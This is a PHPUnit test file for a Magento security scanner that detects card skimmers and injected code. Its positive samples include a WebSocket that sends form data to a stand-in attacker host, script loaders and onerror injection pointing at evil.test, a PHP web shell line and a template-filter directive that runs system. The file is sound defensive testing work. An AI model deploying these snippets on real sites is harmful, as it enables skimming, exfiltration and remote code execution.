<?php

// Copyright (c) 2026 Sam James. Licensed under the Open Software License version 3.0.
// SPDX-License-Identifier: OSL-3.0

declare(strict_types=1);

namespace SamJUK\SecurityBase\Test\Unit\Service;

use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;
use SamJUK\SecurityBase\Service\ContentSignatures;

class ContentSignaturesTest extends TestCase
{
    private const TRUSTED = ['app.magento2.test', 'googletagmanager.com', 'youtube.com'];

    /**
     * Positive samples follow published skimmers (Sansec: svg onload, WebSocket and WebRTC
     * skimmers, Stripe API C2) and the classic GTM/gtag loaders.
     */
    public static function signatures(): array
    {
        $base64 = str_repeat('dmFyIHM9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgnc2NyaXB0Jyk7', 5);
        return [
            'external script' => ['external_script', '<script src="https://evil.test/x.js"></script>', '<script src="https://app.magento2.test/static/x.js"></script><script>var a=1;</script>'],
            'gtag loader with nothing trusted' => ['external_script', '<script async src="https://www.googletagmanager.com/gtag/js?id=G-X"></script>', '<script src="/static/x.js"></script>', []],
            'trusted gtag loader' => ['external_script', "<script src='//cdn.evil.test/gtm.js'></script>", '<script async src="https://www.googletagmanager.com/gtag/js?id=G-X"></script>'],
            'data uri script' => ['external_script', '<script src="data:text/javascript;base64,YWxlcnQoMSk="></script>', '<script src="{{view url=\'js/x.js\'}}"></script><script src="/media/x.js"></script>'],
            'entity-encoded script in layout xml' => ['external_script', '<argument name="text" xsi:type="string">&lt;script src="https://evil.test/c.js"&gt;&lt;/script&gt;</argument>', '<argument name="text" xsi:type="string">&lt;p&gt;hello&lt;/p&gt;</argument>'],
            'svg onload' => ['svg_onload', '<svg width="1" height="1" onload="eval(atob(\'dmFyIHM9\'))"></svg>', '<svg width="1" height="1"><path d="M0 0"/></svg>'],
            'img onerror' => ['onerror', '<img src="x" onerror="var s=document.createElement(\'script\');s.src=\'https://evil.test/a.js\';document.body.appendChild(s)">', '<img src="/media/logo.png" alt="onerror handling guide">'],
            'atob' => ['atob', 'eval(atob("dmFyIHM9"))', '<p>Tea at about 4pm</p>'],
            'Function constructor' => ['function_constructor', 'Function(u83215)["call"]()', '(function(w,d,s,l,i){w[l]=w[l]||[];})(window,document,"script","dataLayer","GTM-X");'],
            'eval' => ['eval', 'window.eval(payload)', 'var medieval = 1; retrieval(1);'],
            'fromCharCode' => ['from_char_code', 'String.fromCharCode(104,116,116,112)', '<p>Character codes</p>'],
            'WebSocket exfil' => ['websocket', 'var ws=new WebSocket("wss://cdn-analytics.evil.test/ws");ws.onopen=function(){ws.send(JSON.stringify(f))}', '<a href="https://example.com/sockets">socket sets</a>'],
            'WebRTC exfil' => ['webrtc', 'var pc=new RTCPeerConnection({iceServers:[{urls:"stun:evil.test"}]})', '<p>Real-time chat</p>'],
            'Stripe secret key C2' => ['stripe_secret_key', 'fetch("https://api.stripe.com/v1/customers",{headers:{Authorization:"Bearer sk_live_51Hxyz"}})', '<script src="https://js.stripe.com/v3/"></script>pk_live_51Hxyz', ['js.stripe.com']],
            'document.write' => ['document_write', 'document.write(\'<script src="//evil.test/x.js"><\/script>\')', '<p>Write to our documents team</p>'],
            'unescape' => ['unescape', 'eval(unescape("%76%61%72"))', '<p>Escape room</p>'],
            'hex escape run' => ['hex_escapes', 'var _0x1="\x68\x74\x74\x70\x73\x3a\x2f\x2f";', 'color: \x66; value \x41'],
            'base64 blob' => ['base64_blob', 'var p="' . $base64 . '";', '<img src="data:image/png;base64,' . $base64 . '">'],
            'php tag' => ['php_tag', '<?php system($_GET["c"]); ?>', '<?xml version="1.0"?><page/>'],
            'php short echo' => ['php_tag', '<?= `id` ?>', '<p>Why? Because.</p>'],
            'iframe' => ['iframe', '<iframe src="https://pay.evil.test/checkout"></iframe>', '<iframe src="https://www.youtube.com/embed/abc"></iframe>'],
            'iframe with no src' => ['iframe', '<iframe srcdoc="<form action=https://evil.test>"></iframe>', '<p>no frames</p>'],
            'php under pub/media' => ['media_php_url', '<img src="https://shop.test/media/catalog/product/cache/ss_1f/sync_9a.php">', '<img src="https://shop.test/media/catalog/product/a.jpg"><a href="/contact.php">'],
        ];
    }

    #[DataProvider('signatures')]
    public function testSignature(string $id, string $positive, string $negative, array $trusted = self::TRUSTED): void
    {
        $scanner = new ContentSignatures();

        $this->assertArrayHasKey($id, $scanner->scan($positive, $trusted), 'positive sample');
        $this->assertArrayNotHasKey($id, $scanner->scan($negative, $trusted), 'negative sample');
    }

    public function testEmailFilterDirectiveOnlyInEmailContext(): void
    {
        $scanner = new ContentSignatures();
        $payload = '{{var this.getTemplateFilter().addAfterFilterCallback(system).filter(id)}}';

        $this->assertArrayHasKey('email_filter_directive', $scanner->scan($payload, [], ContentSignatures::CONTEXT_EMAIL));
        $this->assertArrayHasKey('email_filter_directive', $scanner->scan('{{block class="x" y=filter(1)}}', [], ContentSignatures::CONTEXT_EMAIL));
        $this->assertArrayNotHasKey('email_filter_directive', $scanner->scan($payload));
        $this->assertSame([], $scanner->scan(
            '<p>Order {{var order.increment_id}}</p>{{block class="Magento\\Framework\\View\\Element\\Template" template="Magento_Sales::email/items.phtml"}}',
            [],
            ContentSignatures::CONTEXT_EMAIL
        ));
    }

    public function testSvgOnloadAtobSampleHitsEverySignatureItCarries(): void
    {
        $hits = (new ContentSignatures())->scan('<svg width="1px" height="1px" viewBox="0 0 1 1" onload="eval(atob(\'dmFy\'))"></svg>');

        $this->assertSame(['atob', 'eval', 'svg_onload'], array_keys($hits));
    }

    public function testCleanStoreContentHasNoHits(): void
    {
        $content = '<div class="footer links"><a href="{{store url="about-us"}}">About</a></div>'
            . '<script type="text/x-magento-init">{"*":{"Magento_Ui/js/core/app":{}}}</script>'
            . '<img src="{{media url="wysiwyg/banner.jpg"}}" alt="Banner">';

        $this->assertSame([], (new ContentSignatures())->scan($content, self::TRUSTED));
    }

    public function testEveryPatternCompiles(): void
    {
        foreach (ContentSignatures::PATTERNS + ContentSignatures::EMAIL_PATTERNS as $id => $pattern) {
            $this->assertNotFalse(@preg_match($pattern, ''), $id);
        }
        $this->assertCount(18, ContentSignatures::ids());
    }
}
